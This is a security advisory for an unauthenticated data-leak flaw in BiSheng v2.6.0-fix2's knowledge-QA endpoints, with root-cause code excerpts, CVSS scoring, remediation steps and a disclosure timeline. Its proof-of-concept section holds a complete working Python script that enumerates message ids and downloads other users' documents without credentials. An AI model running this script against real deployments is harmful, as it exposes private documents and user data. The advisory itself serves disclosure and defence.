# BiSheng v2.6.0-fix2 unauthenticated /api/v1/qa/chunk leaks cross-user recall data (CWE-306, CVSS 7.5)

## Summary

BiSheng v2.6.0-fix2 mounts POST /api/v1/qa/chunk and GET /api/v1/qa/keyword without any authentication dependency. Any unauthenticated network caller who supplies or enumerates an integer message_id, the global autoincrement chat-message primary key, receives another user's recall-chunk metadata and chat hit-keywords, and /qa/chunk returns a MinIO presigned URL that downloads the referenced knowledge-base source document; a knowledge base marked PRIVATE is not exempt. No LLM call, API key, account, or embedding model is required for the leak, and sequential enumeration distinguishes existing message ids from nonexistent ones through a fixed response.

## Details

Affected product: BiSheng (dataelement/bisheng)
Affected version: v2.6.0-fix2 (verified; earlier 2.x versions were not dynamically tested). Commit 09b9b4d8, released 2026-08-11.
Component: knowledge QA endpoints /api/v1/qa/chunk and /api/v1/qa/keyword
CWE: CWE-306 (primary), CWE-639

ROOT CAUSE

The QA router is mounted with no authentication dependency:

    src/backend/bisheng/knowledge/api/endpoints/qa.py:16
    router = APIRouter(prefix='/qa', tags=['QA'])

    src/backend/bisheng/api/router.py:47-56
    router = APIRouter(prefix='/api/v1', )
    ...
    router.include_router(qa_router)

No dependency, API key, or principal check is attached to either the router or the two routes. The v1 API requires authentication for equivalent user and knowledge endpoints (an anonymous GET /api/v1/user/info returns 401), so this is a missing control on the QA router, not a deployment-wide anonymous mode.

Both endpoints look up recall chunks by an integer message id only:

    src/backend/bisheng/knowledge/api/endpoints/qa.py:20-27
    @router.get('/keyword')
    async def get_answer_keyword(message_id: int):
        # Get Hitskey
        conter = 3
        while True:
            with get_sync_db_session() as session:
                chunks = session.exec(
                    select(RecallChunk).where(RecallChunk.message_id == message_id)).first()

    src/backend/bisheng/knowledge/api/endpoints/qa.py:41-47
    @router.post('/chunk', status_code=200)
    def get_original_file(message_id: Annotated[int, Body(embed=True)],
                          keys: Annotated[str, Body(embed=True)]):
        # Get Hitskey
        with get_sync_db_session() as session:
            chunks = session.exec(
                select(RecallChunk).where(RecallChunk.message_id == message_id)).all()

The query carries no user or tenant condition, and the RecallChunk model has no owner column:

    src/backend/bisheng/database/models/recall_chunk.py:12-18
    class RecallBase(SQLModelSerializable):
        message_id: Optional[int] = Field(default=None, index=True, unique=False)
        chat_id: str = Field(index=False)
        keywords: str = Field(sa_column=Column(Text))
        chunk: Optional[str] = Field(default=None, sa_column=Column(Text))
        meta_data: Optional[str] = Field(default=None, sa_column=Column(Text))
        file_id: Optional[int] = Field(default=None, index=False)

message_id is the ChatMessage primary key, a global autoincrement integer shared by all users:

    src/backend/bisheng/database/models/message.py:90-91
    class ChatMessage(MessageBase, table=True):
        id: int | None = Field(default=None, primary_key=True)

The response then authorizes file access from a chunk-metadata flag whose default is True:

    src/backend/bisheng/knowledge/api/endpoints/qa.py:64-71
        file_access = chunk_metadata.get('right', True)
        chunk_res['right'] = file_access
        if file_access and file:
            original_url, preview_url = KnowledgeService.get_file_share_url(file.id)
            chunk_res['preview_url'] = preview_url
            chunk_res['original_url'] = original_url
            chunk_res['source'] = file.file_name

The only code that ever writes right=False requires a configured access_url:

    src/backend/bisheng_langchain/vectorstores/retriever.py:27
        access_url: str = None

    src/backend/bisheng_langchain/vectorstores/retriever.py:77-88
        def get_file_access(self, docs: List[Document]):
            file_ids = [doc.metadata.get('file_id') for doc in docs if 'file_id' in doc.metadata]
            if file_ids:
                res = requests.get(self.access_url, json=file_ids)
                if res.status_code == 200:
                    doc_res = res.json().get('data') or []
                    doc_right = {doc.get('docid') for doc in doc_res if doc.get('result') == 1}
                    for doc in docs:
                        if doc.metadata.get('file_id') and doc.metadata.get(
                                'file_id') not in doc_right:
                            doc.page_content = ''
                            doc.metadata['right'] = False

access_url is declared at line 27 but has no assignment site anywhere in the backend, so get_file_access is never reached with a usable URL and right stays at its default True.

get_file_share_url performs no permission check and returns a presigned download URL for the whole source object:

    src/backend/bisheng/knowledge/domain/services/knowledge_service.py:2068-2074
        def get_file_share_url(cls, file_id: int = None, file: KnowledgeFile = None) -> tuple[str, str]:
            if file is None:
                file = KnowledgeFileDao.query_by_id_sync(file_id)
            if not file:
                raise NotFoundError(msg="file not found")
            minio_client = get_minio_storage_sync()

    src/backend/bisheng/core/storage/minio/minio_storage.py:592
        def get_share_link_sync(self, object_name, bucket=None, clear_host: bool = True, expire_days: int = 7) -> str:

    src/backend/bisheng/core/storage/minio/minio_storage.py:608-610
            share_link = self.share_minio_client.presigned_get_object(
                bucket, object_name, expires=timedelta(days=expire_days)
            )

The default expiry is seven days, and clear_host=True rewrites the URL to a frontend-proxied path that the caller can fetch without any MinIO credential.

WHY THIS IS A VULNERABILITY

We tested and rejected the following alternative explanations:

- "These endpoints are only reachable from the user's own chat traceability view." No route-level or router-level authentication dependency exists; the response is selected solely by the caller-supplied message_id. A request with no Cookie and no Authorization header returned another user's record.
- "The right flag hides files from unauthorized viewers." right is read from chunk metadata with a default of True (qa.py:64). The only assignment of right=False depends on an access_url that has no assignment site in the backend, so the flag is always True in a stock deployment. Both verification runs observed right=true together with a working presigned URL.
- "Knowledge-base visibility (PUBLIC or PRIVATE) protects the document." /qa/chunk never consults the knowledge base. After the victim knowledge base was switched to PRIVATE, the anonymous request still returned a working presigned URL and the download still matched byte-for-byte.
- "The message_id is an unguessable secret." message_id is the global autoincrement ChatMessage.id. In the independent rerun, 89 sequential integer ids were probed anonymously; only the victim id returned data and every other id returned the fixed message "No bulkpost found in Trashchunks". A nonexistent id returns the same fixed response, which makes enumeration cheap.
- "The presigned URL is short-lived or bound to the requester." It is a MinIO presigned GET with the default seven-day expiry, minted server-side and not bound to any caller identity. It downloaded the referenced document byte-for-byte; an unsigned request to the same object path returned 403, confirming the URL itself is the capability.
- "Only the recalled fragment is exposed." The response exposes the source file name, file_id, parse_type, bbox coordinates and a download URL for the entire source document. Even the fragment content is probeable through the score field, which returns 1.0 for a correct substring, 0.5 for a partial one and 0.0 for a wrong one.

The same deployment enforces authentication on the regular file-read path: an anonymous GET /api/v1/knowledge/file_share?file_id=29 returned 401, while the same call with an admin token returned 200. The defect is therefore a missing authentication and object-authorization control on the QA router, not a global anonymous mode.

## Proof of Concept

Preconditions:
  - A network-reachable BiSheng deployment; the shipped compose publishes the backend on 7860 (docker/docker-compose.yml:85-86) and the frontend on 3001 (:160-161). The presigned URL is returned as a frontend-relative path, so the download uses the frontend origin.
  - At least one chat message with recall chunks exists. The verified run created a victim fixture under a normal user account; in a real deployment any populated instance has such rows.
  - A target message id may be supplied explicitly, or the script can scan a range to enumerate ids until it finds one that returns data.
  - BISHENG_EXPECT and BISHENG_ORACLE_KEY are optional: the first lets the script print a byte-for-byte comparison, and the second enables the score oracle with a known substring of the victim chunk.
  - No account, cookie, or Authorization header is used for the QA cases.
  - Tested on v2.6.0-fix2 (commit 09b9b4d8).

Setup:
    export BISHENG_BASE=http://127.0.0.1:7860
    export BISHENG_FILE_BASE=http://127.0.0.1:3001
    export BISHENG_MESSAGE_ID=82
    (optional) export BISHENG_EXPECT="the exact victim document body" (optional) export BISHENG_ORACLE_KEY="a substring of the victim chunk" (Windows: use set NAME=value in cmd, or $env:NAME="value" in PowerShell; the script defaults to the two loopback URLs, so the base variables can be omitted locally.)

Save the following as poc_bisheng_qa_chunk_noauth.py, then run:
    python3 poc_bisheng_qa_chunk_noauth.py

Script:

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 unauthenticated /api/v1/qa/chunk leaks cross-user recall data (CWE-306, CVSS 7.5)
# Dynamically verified 2026-11-21 against BiSheng v2.6.0-fix2.

import hashlib
import json
import os
import sys
import urllib.error
import urllib.request

API_BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
FILE_BASE = os.environ.get("BISHENG_FILE_BASE", "http://127.0.0.1:3001").rstrip("/")
MESSAGE_ID = os.environ.get("BISHENG_MESSAGE_ID", "").strip()
SCAN_START = int(os.environ.get("BISHENG_SCAN_START", "1"))
SCAN_END = int(os.environ.get("BISHENG_SCAN_END", "200"))
EXPECT = os.environ.get("BISHENG_EXPECT", "")
ORACLE_KEY = os.environ.get("BISHENG_ORACLE_KEY", "")
RUN_MARKER = "BISHENG_MARKER_" + os.urandom(4).hex()
NO_CREDENTIALS = {}


def request(method, url, body=None, headers=None, timeout=30):
    data = None if body is None else json.dumps(body).encode("utf-8")
    req = urllib.request.Request(url, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    for key, value in (headers or {}).items():
        req.add_header(key, value)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as response:
            return response.status, response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()
    except urllib.error.URLError as exc:
        return -1, repr(exc).encode("utf-8", "replace")


def parse(raw):
    try:
        return json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        return {}


def first_item(data):
    if isinstance(data, list):
        return data[0] if data else {}
    if isinstance(data, dict):
        return data
    return {}


def has_data(status, parsed):
    if status != 200 or parsed.get("status_code") != 200:
        return False
    data = parsed.get("data")
    if data is None:
        return False
    if isinstance(data, (list, dict)) and len(data) == 0:
        return False
    return True


def chunk(message_id, keys=""):
    return request(
        "POST",
        API_BASE + "/api/v1/qa/chunk",
        {"message_id": message_id, "keys": keys},
        headers=NO_CREDENTIALS,
    )


def keyword(message_id):
    return request(
        "GET",
        API_BASE + "/api/v1/qa/keyword?message_id=" + str(message_id),
        headers=NO_CREDENTIALS,
    )


def first_original_url(parsed):
    return first_item(parsed.get("data")).get("original_url") or ""


def find_target():
    if MESSAGE_ID:
        return int(MESSAGE_ID), []
    hits = []
    observations = []
    for candidate in range(SCAN_START, SCAN_END + 1):
        status, raw = chunk(candidate)
        parsed = parse(raw)
        ok = has_data(status, parsed)
        has_url = bool(first_original_url(parsed))
        observations.append((candidate, status, ok, has_url))
        if ok:
            hits.append((candidate, has_url))
    if hits:
        # Prefer a hit that also returned a presigned URL, so Case C is not
        # skipped for a message whose KnowledgeFile row is gone.
        preferred = [c for c, has_url in hits if has_url]
        return (preferred[0] if preferred else hits[0][0]), observations
    return None, observations


def main():
    print("[*] run marker:", RUN_MARKER, "(benign; the script writes no server state)")
    print("[*] API base:", API_BASE)

    # Case 0: control on the same deployment, where authentication is required.
    status, raw = request("GET", API_BASE + "/api/v1/user/info", headers=NO_CREDENTIALS)
    print("[0] anonymous GET /api/v1/user/info -> HTTP", status, "(expected 401)")

    target, observations = find_target()
    if target is None:
        print("[!] no message id with recall chunks found in the scanned range")
        return 2
    print("[*] target message_id:", target)

    # Case A: anonymous recall-chunk metadata and presigned download URL.
    status, raw = chunk(target)
    parsed = parse(raw)
    item = first_item(parsed.get("data"))
    original_url = item.get("original_url") or ""
    print("[A] anonymous POST /api/v1/qa/chunk -> HTTP", status,
          "status_code:", parsed.get("status_code"))
    print("    file_id:", item.get("file_id"), "source:", item.get("source"),
          "parse_type:", item.get("parse_type"), "right:", item.get("right"))
    print("    original_url present:", bool(original_url))

    # Case B: anonymous hit keywords for the same message.
    status, raw = keyword(target)
    print("[B] anonymous GET /api/v1/qa/keyword -> HTTP", status,
          "data:", json.dumps(parse(raw).get("data"), ensure_ascii=False))

    # Case C: fetch the presigned URL with no credentials and hash the body.
    if original_url:
        url = original_url if original_url.startswith("http") else FILE_BASE + original_url
        status, body = request("GET", url, headers=NO_CREDENTIALS, timeout=60)
        print("[C] GET presigned URL -> HTTP", status, "bytes:", len(body),
              "sha256:", hashlib.sha256(body).hexdigest())
        if EXPECT:
            print("    byte-for-byte match:", body.decode("utf-8", "replace") == EXPECT)
    else:
        print("[C] no original_url returned")

    # Case D: enumeration. With a fixed id, probe its neighbors.
    if MESSAGE_ID:
        center = int(MESSAGE_ID)
        window = list(range(max(1, center - 5), center + 6))
        returning = []
        for candidate in window:
            status, raw = chunk(candidate)
            if has_data(status, parse(raw)):
                returning.append(candidate)
        print("[D] ids returning data in window", window[0], "-", window[-1], ":", returning)
    else:
        returning = [c for c, s, ok, has_url in observations if ok]
        print("[D] scanned", len(observations), "ids; data returned for:", returning)

    # Case E: a nonexistent id returns the fixed "No bulkpost" response.
    known = [target] + [c for c, s, ok, has_url in observations]
    ghost = max(known) + 100000
    status, raw = chunk(ghost)
    print("[E] anonymous id", ghost, "-> HTTP", status,
          "status_message:", parse(raw).get("status_message"))

    # Case F: optional content oracle through the score field.
    if ORACLE_KEY:
        status_hit, raw_hit = chunk(target, ORACLE_KEY + ";NOPE")
        status_miss, raw_miss = chunk(target, "ZZZ_NOT_PRESENT")
        hit = first_item(parse(raw_hit).get("data")).get("score")
        miss = first_item(parse(raw_miss).get("data")).get("score")
        print("[F] score with a real chunk substring:", hit, "| with a wrong key:", miss)
    else:
        print("[F] skipped (set BISHENG_ORACLE_KEY to test the score oracle)")

    # Case G: no credentials were sent on any QA request.
    print("[G] every QA request used headers={} with no Cookie and no Authorization")
    print("[*] no server state was written; no cleanup is required")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

Expected result (both runs were performed on 2026-11-21 against v2.6.0-fix2):
  - Case 0: HTTP 401 for the v1 user endpoint; the QA endpoints below return 200 with no credentials.
  - Case A: HTTP 200 with status_code 200. In the primary run, victim message id 82 returned file_id 26, source victim_doc_<run>.txt, parse_type local, right true and a non-empty original_url. The independent rerun against message id 85 returned file_id 29 with the same fields.
  - Case B: HTTP 200 and the victim's hit-keyword list (one unique per-run keyword in the test fixture).
  - Case C: HTTP 200 and a body byte-for-byte equal to the victim document, which contained a unique per-run marker; the presigned URL was valid for seven days. An unsigned request to the same object path returned 403.
  - Case D: the independent rerun scanned 89 sequential integer ids; only the victim id 85 returned data, and every other id returned No bulkpost found in Trashchunks.
  - Case E: HTTP 200 with data null and status_message No bulkpost found in Trashchunks (ids 10082 and 100085 in the two runs).
  - Case F: with a real chunk substring plus a wrong token the score was 0.5; with a wrong key it was 0.0. The independent oracle produced 1.0 (exact), 0.5 (partial) and 0.0 (wrong), and the score changed after a database update, excluding caching.
  - Case G: no Cookie or Authorization header was sent; the victim user (id 28 in the primary run, id 31 in the rerun) was distinct from the file owner (user 1).
  - PRIVATE knowledge base: after the victim knowledge base was set to PRIVATE, the anonymous request still returned a working presigned URL and the download still matched. The regular read endpoint /api/v1/knowledge/file_share?file_id=29 returned 401 anonymously and 200 with an admin token.
  - Cleanup: both runs restored the baseline. Counts were chatmessage 0, recallchunk 0, knowledge 0, knowledgefile 0, user 1, auditlog 10, llm_server 1, llm_model 1, tenant_system_model_config 1, flow 0, flowversion 5; no MinIO original objects, two baseline OpenFGA tuples, six baseline Elasticsearch indices, empty Milvus, and two Redis system keys. The delivered script is read-only and needs no cleanup.

## Impact

Vulnerability class: missing authentication for a critical function (CWE-306) and authorization bypass through a user-controlled key (CWE-639) on the QA traceability endpoints.

Who is affected: a populated BiSheng v2.6.0-fix2 deployment in its default single-tenant configuration that exposes /api/v1 and has chat messages with recall chunks. This was the tested configuration; v2.6.0-fix3 was not tested and v3.0.2 (the latest release known at the time of this report) is not claimed affected.

The endpoints are part of the default v1 router and are not gated by the guest-access setting. qa.py:16 builds APIRouter(prefix='/qa', tags=['QA']) with no dependencies, and src/backend/bisheng/api/router.py:56 includes qa_router unconditionally. qa.py contains no enable_guest_access read; that setting is read only in open_endpoints/api/endpoints/assistant.py:267,287 and flow.py:21. The exposure therefore applies to default deployments, not only to operators who enabled anonymous access.

Multi-tenant caveat: RecallChunk has no tenant_id, so /api/v1/qa/keyword is unaffected by tenant filtering. The full metadata and file-URL leak is scoped to the default single-tenant configuration (multi_tenant.enabled=False, src/backend/bisheng/core/config/multi_tenant.py:9). /api/v1/qa/chunk resolves files through KnowledgeFileDao.get_file_by_ids (qa.py:54); when multi_tenant.enabled=True an anonymous request carries no tenant context and src/backend/bisheng/core/database/tenant_filter.py:331-336 raises NoTenantContextError instead of returning a file, so the file-URL and metadata leak was not observed in that mode.

Attacker capabilities:
  - Read another user's recall-chunk metadata: source file name, file_id, parse_type, bbox coordinates and the right flag.
  - Read another user's chat hit-keywords through /api/v1/qa/keyword.
  - Obtain a seven-day MinIO presigned URL and download the entire source knowledge-base document, including documents in a PRIVATE knowledge base.
  - Enumerate the global message-id space and distinguish existing from nonexistent ids through the fixed "No bulkpost found in Trashchunks" response.
  - Probe the recalled chunk text through the score field (1.0 correct, 0.5 partial, 0.0 wrong), which is an existence oracle over substrings.
  - No account, API key, cookie, LLM call, or embedding model is required.

CVSS 3.1: 7.5 (High) - CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
  AV:N  the v1 API is reachable over the network (shipped compose 7860:7860 at docker/docker-compose.yml:85-86; frontend 3001 at :160-161)
  AC:L  message_id is a sequential integer and the endpoints are open; no special conditions are required
  PR:N  no credentials are required
  UI:N  no other user interaction is required
  S:U   the endpoints and the knowledge-base data are in the same deployment security scope
  C:H   read other users' file metadata, hit-keywords, chunk existence and the entire source document
  I:N   the demonstrated requests are read-only; no data is modified
  A:N   the attack does not affect availability

Alternative scoring:
  - If the MinIO storage / file service is treated as a separate security scope, S:C gives CVSS 3.1 8.6 (High) (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N).
  - If a target-specific message id is treated as a secret, AC:H gives CVSS 3.1 5.9 (Medium) (CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N); sequential enumeration makes AC:L the primary.
  - If only the metadata disclosure is counted and the presigned file access is ignored, C:L gives CVSS 3.1 5.3 (Medium) (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N); the whole-document download makes C:H the primary.

## Affected products

| Field | Value |
|------|------|
| **Vendor** | `dataelement` |
| **Product** | `BiSheng` (`dataelement/bisheng`) |
| **Affected versions** | `2.6.0-fix2` (verified; commit `09b9b4d8`, GitHub Release 2026-08-11). Earlier 2.x versions were not dynamically tested. |
| **Patched versions** | None identified within the tested 2.6.x scope; v3.0.x was not tested for this issue. |

The current default-branch `SECURITY.md` (September 2026) lists 3.0.x as the current release line and states that 2.6.x receives critical fixes only. The v2.6.0-fix2 tag itself ships a November 2024 `SECURITY.md` (14 business days, a 90-day window, and an "All other versions" unsupported table); the current default-branch policy is the one displayed on the project's private report form and is the policy this report is filed under.

The 2.6.x line receives critical fixes only; this report is provided for the maintainers' assessment and does not assert a backport obligation.

## Severity

| Field | Value |
|------|------|
| **Severity** | `High` |
| **Vector string** | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` |
| **Score** | `7.5` |

Computed with the official FIRST CVSS v3.1 formula: ISS = 1-(1-0.56)(1-0.00)(1-0.00) = 0.560000; Impact (S:U) = 6.42 x 0.560000 = 3.595200; Exploitability = 8.22 x 0.85 x 0.77 x 0.85 x 0.85 = 3.887043; Base = roundup(3.595200 + 3.887043) = 7.5.

## Remediation

1. Add a real authentication dependency to qa_router (or to each of the two routes), such as Depends(UserPayload.get_login_user), and reject unauthenticated requests with 401.
2. Enforce object-level authorization: confirm that the resolved message_id belongs to the authenticated caller (join chatmessage.user_id), or verify read permission on the knowledge base that owns the referenced file.
3. Replace the chunk-metadata right flag with a server-side permission check against the file's knowledge base; never default an authorization decision to True.
4. Do not return presigned download URLs from an unauthenticated endpoint. Generate them only after authorization, and consider reducing the default expiry.
5. Treat message_id as non-enumerable defense in depth (for example, UUIDs), but authentication and object authorization are the primary fixes.
6. Until a fix ships, require authentication for /api/v1/qa/* at the gateway or network layer.

## Weaknesses

| # | CWE | Name | Rationale |
|:--:|------|------|-----------|
| 1 (primary) | CWE-306 | Missing Authentication for Critical Function | Primary weakness: the root cause described in Details. |
| 2 | CWE-639 | Authorization Bypass Through User-Controlled Key | Secondary classification supported by the same chain. |

## Timeline

| Date | Event |
|------|-------|
| 2026-11-21 | Dynamically verified against v2.6.0-fix2 |
| 2026-11-25 | Reported privately to the vendor (GitHub Security Advisory GHSA-p464-2vm4-42gj) |
| 2026-12-10 | This advisory published (vendor's 10-business-day response window expired 2026-12-09 with no response) |
| 2026-12-10 | Reported to the vendor (public GitHub issue [#2950](https://github.com/dataelement/bisheng/issues/2950)) |

## Credit

Discovered and documented by Yongbo Yu ([ybyu-ieu](https://github.com/ybyu-ieu)).
